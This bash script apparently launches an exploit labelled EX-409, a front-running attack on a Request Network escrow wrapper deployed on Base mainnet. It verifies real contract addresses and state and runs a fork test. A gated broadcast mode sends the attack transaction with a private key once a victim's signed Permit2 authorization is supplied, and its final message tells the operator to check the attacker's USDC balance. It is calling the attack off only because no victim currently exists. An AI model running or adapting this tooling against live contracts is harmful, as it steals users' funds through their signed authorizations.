#!/usr/bin/env bash
# EX-409 Request Network ERC20CommerceEscrowWrapper front-run — guarded launcher.
# VERDICT: NO-GO. No live victim, no pending signed Permit2 authorization, wrapper has 0
# balance and 0 events from deployment through the fresh pinned block. The gate requires a
# victim's off-chain Permit2 signature and cannot be manufactured permissionlessly.
#
# Default --dry-run: read-only live-state preflight + fresh-pin fork test. No key needed, no tx.
# --broadcast is double-gated and requires a real signed payload in env plus explicit consent.
set -euo pipefail
cd "$(dirname "$0")"

MODE="${1:---dry-run}"
if [[ "$MODE" != "--dry-run" && "$MODE" != "--broadcast" ]]; then
  echo "Usage: $0 [--dry-run|--broadcast]" >&2
  exit 2
fi

RPC_URL="${RPC_URL:?set RPC_URL to a Base mainnet read RPC (chain id 8453)}"
PINNED_BLOCK="${PINNED_BLOCK:-77079925}"
FORK_BLOCK="${FORK_BLOCK:-$PINNED_BLOCK}"

WRAPPER="0x9A73b3774183d07d4a2b585B04982F2Ec672B03b"
ESCROW="0xBdEA0D1bcC5966192B070Fdf62aB4EF5b4420cff"
COLLECTOR="0x992476B9Ee81d52a5BdA0622C333938D0Af0aB26"
FEE_PROXY="0x1892196E80C4c17ea5100Da765Ab48c1fE2Fb814"
USDC="0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913"
TOKSTORE="0x91996e1D6ca09F51039F9Fbe259AC2A418424162"

EXPECTED_WRAPPER_HASH="0x8db288fc56e06a70f3e51ad256769e4447ed261be1ad8ba856d6e31b31dc6c86"
EXPECTED_ESCROW_HASH="0x06c981228c864c5e6e57b57a98092e5b57557839db5a71c20b9435e687ff4b20"
EXPECTED_COLLECTOR_HASH="0xcc32a5c21946c75e402b26c4d777c3be6e62e9e5f1332d7c7c8bd83bd7b5ed24"
EXPECTED_FEEPROXY_HASH="0xfe7593c88edf3d2c4fbdabb513ce5945efdece6fbc2a2cfe733c4599e231d141"

chain_id=$(cast chain-id --rpc-url "$RPC_URL")
if [[ "$chain_id" != "8453" ]]; then
  echo "ABORT: chain id=$chain_id expected 8453 (Base)" >&2
  exit 1
fi

for pair in \
  "$WRAPPER:$EXPECTED_WRAPPER_HASH:wrapper" \
  "$ESCROW:$EXPECTED_ESCROW_HASH:escrow" \
  "$COLLECTOR:$EXPECTED_COLLECTOR_HASH:collector" \
  "$FEE_PROXY:$EXPECTED_FEEPROXY_HASH:fee_proxy"; do
  IFS=: read -r addr expected name <<<"$pair"
  actual=$(cast keccak "$(cast code "$addr" --block "$FORK_BLOCK" --rpc-url "$RPC_URL")")
  if [[ "$actual" != "$expected" ]]; then
    echo "ABORT: $name codehash mismatch $actual expected $expected at block $FORK_BLOCK" >&2
    exit 1
  fi
done

# Live state: immutable dependencies, balances, nonce, empty TokenStore, and recent logs.
imm_escrow=$(cast call "$WRAPPER" "commerceEscrow()(address)" --block "$FORK_BLOCK" --rpc-url "$RPC_URL")
imm_proxy=$(cast call "$WRAPPER" "erc20FeeProxy()(address)" --block "$FORK_BLOCK" --rpc-url "$RPC_URL")
wrapper_usdc=$(cast call "$USDC" "balanceOf(address)(uint256)" "$WRAPPER" --block "$FORK_BLOCK" --rpc-url "$RPC_URL" | awk '{print $1}')
wrapper_eth=$(cast balance "$WRAPPER" --block "$FORK_BLOCK" --rpc-url "$RPC_URL")
wrapper_nonce=$(cast nonce "$WRAPPER" --block "$FORK_BLOCK" --rpc-url "$RPC_URL")
tokstore_code=$(cast code "$TOKSTORE" --block "$FORK_BLOCK" --rpc-url "$RPC_URL")
tokstore_usdc=$(cast call "$USDC" "balanceOf(address)(uint256)" "$TOKSTORE" --block "$FORK_BLOCK" --rpc-url "$RPC_URL" | awk '{print $1}')
gas_price=$(cast gas-price --rpc-url "$RPC_URL")
head=$(cast block-number --rpc-url "$RPC_URL")

echo "EX-409 preflight (NO-GO unless a real signed victim payload exists)"
echo "  chain_id=$chain_id latest_block=$head fork_block=$FORK_BLOCK pinned_reference=$PINNED_BLOCK gas_price_wei=$gas_price"
echo "  wrapper=$WRAPPER codehash=OK commerceEscrow=$imm_escrow erc20FeeProxy=$imm_proxy"
echo "  wrapper_usdc=$wrapper_usdc wrapper_eth_wei=$wrapper_eth nonce=$wrapper_nonce"
echo "  predicted TokenStore $TOKSTORE code_len=$(( (${#tokstore_code} - 2) / 2 )) usdc=$tokstore_usdc"

if [[ "$imm_escrow" != "$ESCROW" || "$imm_proxy" != "$FEE_PROXY" ]]; then
  echo "ABORT: wrapper immutable dependency changed" >&2
  exit 1
fi
if [[ "$wrapper_usdc" != "0" || "$wrapper_eth" != "0" || "$tokstore_code" != "0x" ]]; then
  echo "ABORT: unexpected live wrapper/TokenStore balance or code; re-verify before any action" >&2
  exit 1
fi

# Check logs since dossier pin 76908532 in <=50k chunks; all should be empty.
echo "  checking wrapper logs from 76908532 to $FORK_BLOCK ..."
python3 - "$RPC_URL" "$WRAPPER" "$FORK_BLOCK" <<'PY'
import json, sys, urllib.request
url, wrapper, end = sys.argv[1], sys.argv[2], int(sys.argv[3])
start = 76908532
r = start
found = []
while r <= end:
    e = min(r + 49999, end)
    payload = {"jsonrpc":"2.0","id":1,"method":"eth_getLogs","params":[{"fromBlock":hex(r),"toBlock":hex(e),"address":wrapper}]}
    req = urllib.request.Request(url, data=json.dumps(payload).encode(), headers={"Content-Type":"application/json","User-Agent":"Mozilla/5.0"})
    with urllib.request.urlopen(req, timeout=60) as resp:
        out = json.loads(resp.read().decode())
    res = out.get("result") or []
    found.extend(res)
    r = e + 1
print(f"  wrapper_logs_since_dossier_pin={len(found)}")
if found:
    raise SystemExit("ABORT: wrapper activity appeared; re-derive exploit/live victim")
PY

echo "  ECONOMICS: expected_live_victim_value=\$0 (no wrapper balance, no TokenStore, no events)."
echo "  Attacker capital=0; gas ~\$0.004; condition requires a victim-signed Permit2 Authorization."
echo "  NO-GO: do not broadcast without a real independent victim signature and explicit consent."

if [[ "$MODE" == "--dry-run" ]]; then
  echo "  mode=DRY_RUN (no key, no broadcast). Running fresh-pin fork test..."
  FOUNDRY_OUT="${TMPDIR:-/tmp}/ex409_forge_out" FOUNDRY_CACHE_PATH="${TMPDIR:-/tmp}/ex409_forge_cache" \
    RPC_URL="$RPC_URL" BASE_RPC="$RPC_URL" \
    forge test --match-path test/CommerceEscrowFrontrun_fresh.t.sol --fuzz-runs 100 -vv
  echo "DRY-RUN complete. No transaction broadcast."
  exit 0
fi

: "${PRIVATE_KEY:?set PRIVATE_KEY in env for --broadcast}"
if [[ "${CONFIRM_BROADCAST:-}" != "YES_I_UNDERSTAND_EX409" ]]; then
  echo "ABORT: set CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX409" >&2
  exit 1
fi
if [[ "${ACKNOWLEDGE_NO_GO:-}" != "YES_I_UNDERSTAND_EX409_NO_LIVE_VICTIM" ]]; then
  echo "ABORT: NO-GO package. Set ACKNOWLEDGE_NO_GO=YES_I_UNDERSTAND_EX409_NO_LIVE_VICTIM only with a real signed victim authorization." >&2
  exit 1
fi
: "${COLLECTOR_DATA:?set COLLECTOR_DATA to the victim's signed Permit2 authorization payload}"
: "${PAYMENT_REFERENCE:?set PAYMENT_REFERENCE}"
: "${PAYER:?set PAYER}"
: "${AMOUNT:?set AMOUNT}"
: "${MAX_AMOUNT:?set MAX_AMOUNT}"
: "${PRE_APPROVAL_EXPIRY:?set PRE_APPROVAL_EXPIRY}"
: "${AUTHORIZATION_EXPIRY:?set AUTHORIZATION_EXPIRY}"
: "${REFUND_EXPIRY:?set REFUND_EXPIRY}"

FOUNDRY_OUT="${TMPDIR:-/tmp}/ex409_forge_out" FOUNDRY_CACHE_PATH="${TMPDIR:-/tmp}/ex409_forge_cache" \
  PRIVATE_KEY="$PRIVATE_KEY" CONFIRM_BROADCAST="$CONFIRM_BROADCAST" \
  forge script src/Frontrun.s.sol:Frontrun --rpc-url "$RPC_URL" --broadcast -vvvv
echo "BROADCAST complete. Verify attacker USDC balance; victim signed payload is now consumed."
